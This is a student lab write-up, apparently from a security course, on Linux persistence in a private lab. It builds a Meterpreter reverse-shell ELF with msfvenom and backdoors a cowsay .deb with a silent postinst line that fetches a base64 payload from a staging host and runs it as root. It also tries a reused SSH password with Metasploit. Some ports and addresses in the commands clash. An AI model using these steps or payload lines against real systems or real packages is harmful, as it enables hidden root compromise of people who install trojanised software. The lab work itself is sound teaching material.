# Prep Setting up EasyTier

**Download from the EasyTier Github releases page 

Download this zip file onto your Linux VM 
https://github.com/EasyTier/EasyTier/releases/download/v2.7.0/easytier-linux-x86_64-v2.7.0.zip

You already built a backdoor application against Windows. Linux works the same way. The payload generator is still msfvenom, and the command changes in one place: the format flag is -f elf instead of -f exe. ELF is the native executable format on Linux, the way PE is on Windows.

Unzip: 
```
cd ~/Downloads
unzip easytier-linux-x86_64-v2.7.0.zip
```
Move needed files to correct directory: 
```
sudo mkdir -p /opt/easytier
sudo mv easytier-core easytier-cli /opt/easytier
```
Get your service file from: https://tinyurl.com/vk3daf49 

Copy it to systemd: 
```
cp ~/Downloads/first.last-easytier.service /etc/systemd/system/easytier.service
```
Reload systemd and start Easytier: 
```
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service
```
Verify Easytier works: 
```
sudo /opt/easytier/easytier-cli peer
```
Expected output: 


You should now be able to SSH to your machine

<img width="987" height="227" alt="image" src="https://github.com/user-attachments/assets/ecc7a3ce-cbdf-4d66-a891-35b2cb955322" />

---

# Task 1 Backdoor an application 

Creating the package, on our linux box we are going to use MSF venom 

```
# The Windows lab used -f exe. On Linux, use -f elf.
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```
- I will be using 12443

<img width="1036" height="172" alt="image" src="https://github.com/user-attachments/assets/2b2982a2-954a-4dec-9eae-bb3f322e6513" />


**Now you can start up your python server and transfer it to your SSH VM**

```
python3 -m uploadserver 8000
```

### Then SSH into your victim VM 
```
ssh bthomas@192.169.77.50
```

### Now we need to curl over our backdoor msfvenom that we created 

```
curl http://192.168.77.60:8000/~/Desktop -o backdoor
```
<img width="817" height="90" alt="image" src="https://github.com/user-attachments/assets/880bdaa1-0421-49a5-964e-3060deac393a" />
<img width="772" height="185" alt="image" src="https://github.com/user-attachments/assets/dea90a9f-21cc-43f1-b5d0-f309efddf5ef" />

### Now run the msfvenom backdoor while we have a Meterpreter session up and running waiting to catch it
```
msfconsole -q 
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT 12443
exploit -j 
```
<img width="810" height="281" alt="image" src="https://github.com/user-attachments/assets/1e44490b-6c45-48f5-91b1-eb8902ee548e" />

### Then on our victim we are going to run backdoor to create a session 

<img width="842" height="255" alt="image" src="https://github.com/user-attachments/assets/7fe10ded-1c7b-4251-b323-8025b98aebfe" />

## Command Cross Over 

Linux Meterpreter and Windows Meterpreter share a name and not much else. Some commands behave identically, some produce different output, and some do not exist. Finding out which commands cross over is the point of this task. Take the six Meterpreter enumeration commands you used on Windows, run each one against your Linux session, and record what happens.
```
sessions -i 1
```

|Meterpreter Command| Worked in Linux? (Y/N)| Notes|
|-|-|-|
|`getuid`|Y|<img width="262" height="43" alt="image" src="https://github.com/user-attachments/assets/6b469f6d-d6d8-43cc-8fde-37c7b6473a19" />|
|`sysinfo`|Y|<img width="352" height="147" alt="image" src="https://github.com/user-attachments/assets/2f2fe9a1-fa6e-4985-bc13-fa4ee052effe" />|
|`getprivis`|N|<img width="810" height="42" alt="image" src="https://github.com/user-attachments/assets/2e4e582b-5970-46e0-8c0c-9e8f49fdfd36" />|
|'ps'|Y|<img width="620" height="322" alt="image" src="https://github.com/user-attachments/assets/8c3b143a-3fbd-4c90-84d0-b1d79fef06db" />|
|-|-|-|
|-|-|-|

# Backdoor a .deb Package 

## Why this is a good cover 

Debian packages can carry maintainer scripts that dpkg runs at install time. The postinst script runs after the package files are unpacked, and dpkg -i runs it as root. A modified package therefore executes whatever you place in that script with full privileges on the machine where it is installed. Attackers hide inside legitimate software for exactly this reason. You will take a real application package, add a payload line to its postinst script, and install it on your own container.

Any .deb will do. This walkthrough uses Wave Terminal, waveterm-linux-amd64-0.14.5.deb, because it was the first .deb I found on my workstation while building the lab.

### First thing we need to do is encode our backdoor as base64

On out Kali box champuser@kali base encode the backdoor rat 
```
cd ~
base64 backdoor > y.b
ls -l y.b
```
<img width="611" height="77" alt="image" src="https://github.com/user-attachments/assets/6893db2b-8ea2-420f-a61f-fd36de2c657f" />


Then on our Meterpreter session started via out champuser@kali box 
```
background
set ExitOnSession false
run -j
```
<img width="622" height="120" alt="image" src="https://github.com/user-attachments/assets/7287e4d5-7e1d-4405-9558-b03a874d3771" />


### Now back on tcarpenter@ws-21 we can download the .deb package and unpack it 
```
apt download cowsay && ls -l *.deb
```
### Now we can unpack our .deb file 

dpkg-deb -R extracts a package into a plain directory tree with two parts. The DEBIAN/ directory holds the control files and maintainer scripts. Everything else (usr/, opt/, and so on) is the filesystem payload that installs onto the machine.

```
dpkg-deb -R cowsay_3.03+dfsg2-8_all.deb cowsay_mod
ls -l cowsay_mod/DEBIAN/
```
Then create a postinst file and modify it

Append your payload line at the end of the file. The script runs as root during installation, so the line inherits root. It also has to stay silent while it runs. The next section gives you the exact line and explains why each piece is shaped the way it is.

```
cd ~/cowsay_mod/DEBIAN
[ -f postinst ] || printf '#!/bin/sh\n' > postinst
echo 'curl --silent http://192.168.77.60:8000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &' >> postinst
chmod 0755 postinst
cat postinst
```
- Each piece does one job 
  - `curl --silent http://192.168.77.60:4000/y.b` pulls the base64-encoded payload from your staging server. 192.168.77.60 is your C2 host (your Kali VM), and the 2>/dev/null drops curl's errors.
  - `base64 -d > /dev/shm/runrun` decodes the stream straight into a file. The base64 wrapper keeps a raw binary from ever sitting in a staging directory, and its own errors are dropped too.
  - `/dev/shm` is a tmpfs filesystem. Files there live in memory and vanish on reboot.
  - `chmod +x /dev/shm/runrun` makes the dropped file executable.
  - `>/dev/null 2>&1` hides everything the payload prints. Order matters here: point stdout at /dev/null first, then send stderr to wherever stdout goes. The other way around leaves stderr attached to the terminal.
  - The trailing & backgrounds the entire command chain, so postinst finishes right away while the payload runs quietly behind the installer.

### Now start a python server on champuser@kali 
```
python3 -m http.server 4000
```

### Then on our ws-11 box test to make sure it works
```
curl -s http://192.168.77.60:8000/y.b | wc -c
```

### if it works we can then build backup and run our .deb

dpkg-deb -b packs the modified directory tree back into a .deb. The result carries your postinst changes and looks like the original package to anyone who installs it.

Install with dpkg -i. The postinst script runs as root, the payload line executes in the background, and the installer output stays clean. Your job is to confirm the session comes back to your C2 handler.
```
cd ~
mv cowsay_3.03+dfsg2-8_all.deb cowsay_3.03+dfsg2-8_all.deb.bk
dpkg-deb -b cowsay_mod cowsay_3.03+dfsg2-8_all.deb
ls -l cowsay_3.03+dfsg2-8_all.deb*

#Running the package 

sudo dpkg -i cowsay_3.03+dfsg2-8_all.deb
```
If nothing comes back, check the silent line first. A wrong URL or port fails quietly by design, so run the curl part by hand from the container before you blame the handler.

[Video](https://drive.google.com/file/d/1TQ8Fxi6DrlDYrysXZf5xpr85WQp_bZ62/view?usp=sharing)

### Cleaning up 
```
sudo rm /dev/shm/runrun
```
<img width="505" height="73" alt="image" src="https://github.com/user-attachments/assets/f8cdbb62-857e-4239-9dd3-bfdd07f2e25e" />

---

# Stolen Credentials: ssh_login

Password reuse is one of the quietest ways into a network. People repeat passwords across accounts and machines, so a credential from one place often opens another. Attackers sweep harvested logins across every SSH port they can find and keep whatever sticks. This task plays that role against your own container, using the course account and password you already have.

The tooling is your choice. Metasploit has a built-in module for this job: auxiliary/scanner/ssh/ssh_login, which takes a host, a port, and a set of credentials and tries SSH logins for you. Any SSH client or script does the same work. Metasploit simply carries modules that expedite many of the manual tasks you would run by hand.

Every Metasploit module ships with its own settings, and each one demands different values. Run show options as soon as a module is loaded. It lists what is required, what is optional, and which defaults are in play. Most failed module runs trace back to a setting nobody filled in.

```
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS 192.168.77.50
set RPORT 22
set USERNAME tcarpenter
set PASSWORD ChamplainPickles1
run
sessions
```

<img width="817" height="285" alt="image" src="https://github.com/user-attachments/assets/828008af-d71c-446e-8ba3-f1d62e028648" />


### Document and clean up 


|Check | Result|
|-- | --|
|ELF payload session | session 1, tcarpenter @ ws-21|
|Enumeration table | six rows filled, 5 Y / 1 N|
|Backdoored .deb | install was silent, session came back as root|
|ssh_login session | session 4, shell as tcarpenter (sudo)|
|Payload removed | /dev/shm/runrun deleted|
|No strays | ps aux shows no payload processes|

## Teardown 

Take down what you built. Remove the payload file, close your sessions, and stop any handler still listening. If the backdoored package is still installed on your container, remove it or reinstall the clean copy from the .deb.bk backup. Then check ps for anything you left running.

```
# ws-21
sudo rm -f /dev/shm/runrun
ps aux | grep -iE 'runrun|backdoor' | grep -v grep || echo "No payload processes running"
sudo dpkg -r cowsay
rm -f /tmp/backdoor
# Kali (msfconsole)
sessions -K
jobs -K
```

<img width="572" height="315" alt="image" src="https://github.com/user-attachments/assets/5af16931-d913-448f-aeae-c61158f121f0" />
<img width="832" height="182" alt="image" src="https://github.com/user-attachments/assets/0c46db84-08e9-40e3-bcd0-9b9e28a572e9" />
